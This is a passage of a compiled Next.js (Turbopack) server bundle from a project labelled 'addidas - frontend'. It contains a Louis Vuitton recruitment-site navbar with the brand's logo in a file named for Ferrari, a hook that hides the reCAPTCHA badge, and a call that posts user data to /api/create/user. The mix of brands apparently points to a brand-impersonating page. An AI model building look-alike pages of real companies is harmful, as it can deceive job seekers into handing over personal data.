module.exports = [
"[project]/Desktop/addidas - frontend/styles/Home.module.css [ssr] (css module)", ((__turbopack_context__) => {

__turbopack_context__.v({
});
}),
"[project]/Desktop/addidas - frontend/hooks/useHideRecaptchaBadge.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useHideRecaptchaBadge",
    ()=>useHideRecaptchaBadge
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
function useHideRecaptchaBadge(active = true) {
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (!active) return;
        const style = document.createElement("style");
        style.id = "hide-recaptcha-badge";
        style.innerHTML = `.grecaptcha-badge{visibility:hidden !important;}`;
        document.head.appendChild(style);
        return ()=>{
            if (style.parentNode) style.parentNode.removeChild(style);
        };
    }, [
        active
    ]);
}
}),
"[externals]/styled-components [external] (styled-components, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("styled-components", () => require("styled-components"));

module.exports = mod;
}),
"[project]/Desktop/addidas - frontend/assets/images/FLogo.png (static in ecmascript, tag client)", ((__turbopack_context__) => {

__turbopack_context__.v("/_next/static/media/FLogo.c0caa2e2.png");}),
"[project]/Desktop/addidas - frontend/assets/images/FLogo.png.mjs { IMAGE => \"[project]/Desktop/addidas - frontend/assets/images/FLogo.png (static in ecmascript, tag client)\" } [ssr] (structured image object with data url, ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$images$2f$FLogo$2e$png__$28$static__in__ecmascript$2c$__tag__client$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/assets/images/FLogo.png (static in ecmascript, tag client)");
;
const __TURBOPACK__default__export__ = {
    src: __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$images$2f$FLogo$2e$png__$28$static__in__ecmascript$2c$__tag__client$29$__["default"],
    width: 236,
    height: 236,
    blurWidth: 8,
    blurHeight: 8,
    blurDataURL: "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAgAAAAICAYAAADED76LAAABE0lEQVR42gEIAff+AFv7/wA/y/0YRLv9ekW7/cJFu/3CRLr9ej7K/RhV+/8AADjZ/hgRrfqpFaH6+h+m+v9Puvv/QbT7+hKu+qkx2v4YAD+t+HoRl/X6EZf1/3TC+v/e8P7/f8b5/xSY9fo4q/h6AD2j9MIOjPH/H5Xy/6jW+v+13Pv/J5jz/w6M8f82oPPDADqa8MIKgu3/b7X0/+jz/f/q9P3/cbb0/wuC7f8zlvDDADeO73sHd+n6G4Lq/6nP9/+w0/j/G4Hq/wd36fovie57ADOG+RgDbOqqBW3k+pnD9P+hyPX/Bm7k+gNt6aorgfcYAFWp/gArhO8ZLX7nfKnK9cSvzvbELX7ofCuG7xlOpv4AC7amghRpoZAAAAAASUVORK5CYII="
};
}),
"[externals]/axios [external] (axios, esm_import)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

const mod = await __turbopack_context__.y("axios");

__turbopack_context__.n(mod);
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, true);}),
"[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

// API Configuration
__turbopack_context__.s([
    "buildApiUrl",
    ()=>buildApiUrl,
    "getSocketUrl",
    ()=>getSocketUrl
]);
const API_CONFIG = {
    // Single backend URL for both API and Socket.IO
    BACKEND_URL: ("TURBOPACK compile-time value", "") || "http://localhost:5000"
};
const buildApiUrl = (endpoint)=>{
    const baseUrl = API_CONFIG.BACKEND_URL;
    var url = `${baseUrl}${endpoint}`;
    return url;
};
const getSocketUrl = ()=>{
    return API_CONFIG.BACKEND_URL;
};
}),
"[project]/Desktop/addidas - frontend/hooks/SendData.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>SendData
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/axios [external] (axios, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
function SendData(params) {
    return __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__["default"].post((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/create/user`), params, {
        timeout: 10000,
        headers: {
            "Content-Type": "application/json"
        }
    }).then((res)=>{
        return res;
    }).catch((err)=>{
        return {
            error: err.message,
            code: err.code
        };
    });
}
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
;
const LouisVuittonNavbar = ()=>{
    const [active, setActive] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [menuOpen, setMenuOpen] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const menuItems = [
        {
            label: "La Maison"
        },
        {
            label: "Work Culture"
        },
        {
            label: "Sustainability"
        },
        {
            label: "News"
        }
    ];
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("header", {
        className: "w-full bg-white border-b border-gray-200 px-6 md:px-12 py-4 flex items-center justify-between fixed top-0 left-0 z-[40]",
        children: [
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("nav", {
                className: "hidden lg:flex items-center gap-8",
                children: menuItems.map((item)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                        onClick: ()=>setActive(item.label),
                        className: `text-sm font-[lvl] font-semibold tracking-wide transition-colors duration-200 whitespace-nowrap relative group ${active === item.label ? 'text-black' : 'text-gray-700 hover:text-black'}`,
                        children: item.label
                    }, item.label, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 19,
                        columnNumber: 11
                    }, ("TURBOPACK compile-time value", void 0)))
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                lineNumber: 17,
                columnNumber: 7
            }, ("TURBOPACK compile-time value", void 0)),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                onClick: ()=>setMenuOpen(!menuOpen),
                className: "lg:hidden flex flex-col gap-1 w-6 h-6 justify-center",
                "aria-label": "Menu",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                        className: `w-full h-[1px] bg-black transition-all duration-300 ${menuOpen ? 'rotate-45 translate-y-1.5' : ''}`
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 38,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                        className: `w-full h-[1px] bg-black transition-all duration-300 ${menuOpen ? 'opacity-0' : ''}`
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 39,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0)),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                        className: `w-full h-[1px] bg-black transition-all duration-300 ${menuOpen ? '-rotate-45 -translate-y-1.5' : ''}`
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 40,
                        columnNumber: 9
                    }, ("TURBOPACK compile-time value", void 0))
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                lineNumber: 33,
                columnNumber: 7
            }, ("TURBOPACK compile-time value", void 0)),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "absolute left-1/2 transform -translate-x-1/2",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                    role: "img",
                    viewBox: "0 0 283.46 60.66",
                    version: "1.1",
                    focusable: "false",
                    xmlns: "http://www.w3.org/2000/svg",
                    xmlnsXlink: "http://www.w3.org/1999/xlink",
                    "aria-label": "Find your next job and build your career at Louis Vuitton by applying on our recruitment website",
                    "aria-hidden": "true",
                    className: "w-32 md:w-48 h-auto",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                        stroke: "none",
                        strokeWidth: "1",
                        fill: "currentColor",
                        fillRule: "evenodd",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "282.91 .55 279.29 .55 278.74 1.1 278.74 18.35 260.39 0 259.84 .55 259.84 28.35 260.39 28.9 264.02 28.9 264.57 28.35 264.57 10.87 282.6 28.9 283.46 28.9 283.46 1.1 282.91 .55",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 400
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "192.13 1.1 192.13 5.28 196.85 5.28 196.85 28.9 201.57 28.9 201.57 5.28 205.75 5.28 206.3 4.72 206.3 .55 192.68 .55 192.13 1.1",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 621
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "209.45 1.1 209.45 5.28 214.17 5.28 214.17 28.9 218.9 28.9 218.9 5.28 223.07 5.28 223.62 4.72 223.62 .55 210 .55 209.45 1.1",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 794
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "4.72 .55 .55 .55 0 1.1 0 28.9 14.17 28.9 14.17 24.17 4.72 24.17 4.72 .55",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 964
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M31.5,.55c-7.83,0-14.17,6.35-14.17,14.17s6.35,14.17,14.17,14.17,14.17-6.35,14.17-14.17S39.32,.55,31.5,.55Zm0,23.62c-5.22,0-9.45-4.23-9.45-9.45s4.23-9.45,9.45-9.45,9.45,4.23,9.45,9.45-4.23,9.45-9.45,9.45Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 1084
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M240.94,.55c-7.83,0-14.17,6.35-14.17,14.17s6.35,14.17,14.17,14.17,14.17-6.35,14.17-14.17-6.35-14.17-14.17-14.17Zm0,23.62c-5.22,0-9.45-4.23-9.45-9.45s4.23-9.45,9.45-9.45,9.45,4.23,9.45,9.45-4.23,9.45-9.45,9.45Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 1324
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M66.69,.55l-.55,.55V19.45c0,2.61-2.12,4.72-4.72,4.72s-4.72-2.12-4.72-4.72V1.1l-.55-.55h-3.62l-.55,.55V19.45c0,5.22,4.23,9.45,9.45,9.45s9.45-4.23,9.45-9.45V1.1l-.55-.55h-3.62Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 1570
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "80.31 1.1 80.31 28.9 84.49 28.9 85.04 28.35 85.04 .55 80.87 .55 80.31 1.1",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 1781
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M165.91,.55l-.55,.55V19.45c0,2.61-2.12,4.72-4.72,4.72s-4.72-2.12-4.72-4.72V1.1l-.55-.55h-3.62l-.55,.55V19.45c0,5.22,4.23,9.45,9.45,9.45s9.45-4.23,9.45-9.45V1.1l-.55-.55h-3.62Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 1902
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "179.53 1.1 179.53 28.9 183.7 28.9 184.25 28.35 184.25 .55 180.08 .55 179.53 1.1",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 2114
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M102.76,12.56c-1.54-.85-2.01-1.15-3.15-1.89-1.06-.68-1.64-1.48-1.57-2.76,.09-1.7,1.61-3.03,3.23-3.03,1.36,0,2.62,.75,3.19,1.97h.87l2.76-2.76c-1.44-2.1-4.05-3.54-6.81-3.54s-4.41,.9-5.67,2.05c-1.63,1.49-2.64,3.62-2.64,5.83,0,2.96,1.66,5.43,3.23,6.34,1.53,.89,5.04,2.83,5.04,2.83,1.94,.93,2.25,2.73,2.01,3.94-.31,1.53-1.87,3.07-4.21,2.76-1.15-.16-2.36-1.02-2.91-1.46l-1.22-1.02-3.54,3.62c1.63,1.92,3.14,2.86,5.63,3.46,.88,.2,2.06,.28,2.72,.28,5.08,0,9.02-4.38,9.02-9.09s-4.26-6.59-5.94-7.52Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 2241
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                            points: "134.17 17.83 127.01 .55 121.89 .55 133.62 28.9 134.17 29.45 134.72 28.9 146.46 .55 141.34 .55 134.17 17.83",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 2766
                                        }, ("TURBOPACK compile-time value", void 0))
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                    lineNumber: 45,
                                    columnNumber: 397
                                }, ("TURBOPACK compile-time value", void 0)),
                                " ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M122.59,55.96c0,1.86-.36,2.99-1.19,3.77-.65,.58-1.57,.93-2.52,.93-1.21,0-2.22-.4-3.15-1.27l1.57-1.92c.34,.5,.79,.77,1.31,.77s.99-.3,1.17-.81c.14-.38,.18-.77,.18-1.9v-8.66h2.62v9.08Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 2927
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M141.42,53.62c0,3.97-3.17,7.02-7.26,7.02s-7.12-3.09-7.12-7.12,3.23-6.94,7.22-6.94,7.16,3.09,7.16,7.04Zm-11.68-.06c0,2.6,2,4.68,4.5,4.68s4.48-2.08,4.48-4.64-2-4.62-4.5-4.62-4.48,2.08-4.48,4.58Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 3145
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M145.86,46.88h3.33c1.55,0,2.6,.26,3.29,.81,.75,.58,1.21,1.63,1.21,2.74,0,.73-.2,1.43-.5,1.92-.22,.3-.44,.48-.97,.81,.91,.2,1.33,.4,1.76,.85,.6,.6,.97,1.55,.97,2.54,0,1.07-.42,2.08-1.19,2.76-.79,.71-1.86,1.03-3.35,1.03h-4.54v-13.46Zm3.37,5.61c1.35,0,2.04-.58,2.04-1.76s-.69-1.73-2-1.73h-.79v3.49h.75Zm.38,5.73c1.78,0,2.62-.61,2.62-1.86,0-.65-.28-1.19-.79-1.49-.46-.3-.89-.38-1.98-.38h-.99v3.73h1.13Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 3374
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        " ",
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                            d: "M165.9,49.95c-.71-.79-1.33-1.09-2.18-1.09-1.07,0-1.9,.67-1.9,1.49,0,.73,.46,1.11,2.04,1.69,1.47,.54,2.08,.83,2.68,1.35,.79,.67,1.19,1.63,1.19,2.82,0,2.64-1.9,4.44-4.68,4.44-1.96,0-3.41-.81-4.62-2.56l1.69-1.63c.61,1.15,1.61,1.8,2.82,1.8s2.08-.79,2.08-1.9c0-.54-.24-1.01-.73-1.35-.26-.18-.79-.4-1.88-.81-2.42-.89-3.31-1.86-3.31-3.63,0-2.26,1.78-3.91,4.2-3.91,1.47,0,2.82,.5,3.95,1.49l-1.37,1.8Z",
                                            className: "cls-1"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                            lineNumber: 45,
                                            columnNumber: 3809
                                        }, ("TURBOPACK compile-time value", void 0))
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                    lineNumber: 45,
                                    columnNumber: 2924
                                }, ("TURBOPACK compile-time value", void 0))
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                            lineNumber: 45,
                            columnNumber: 394
                        }, ("TURBOPACK compile-time value", void 0))
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                        lineNumber: 45,
                        columnNumber: 322
                    }, ("TURBOPACK compile-time value", void 0))
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                    lineNumber: 45,
                    columnNumber: 9
                }, ("TURBOPACK compile-time value", void 0))
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                lineNumber: 44,
                columnNumber: 7
            }, ("TURBOPACK compile-time value", void 0)),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "hidden lg:flex items-center gap-6",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                        className: "flex items-center gap-2 text-sm font-light hover:text-gray-600 transition-colors duration-200 group font-[lvl]",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                className: "w-4 h-4",
                                fill: "none",
                                stroke: "currentColor",
                                viewBox: "0 0 24 24",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("circle", {
                                        cx: "12",
                                        cy: "12",
                                        r: "10",
                                        strokeWidth: "1.5"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                        lineNumber: 53,
                                        columnNumber: 13
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                        strokeLinecap: "round",
                                        strokeLinejoin: "round",
                                        strokeWidth: "1.5",
                                        d: "M2 12h20M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/FerrariNavigation.js",
                                        lineNumber: 54,
                                        columnNumber: 13
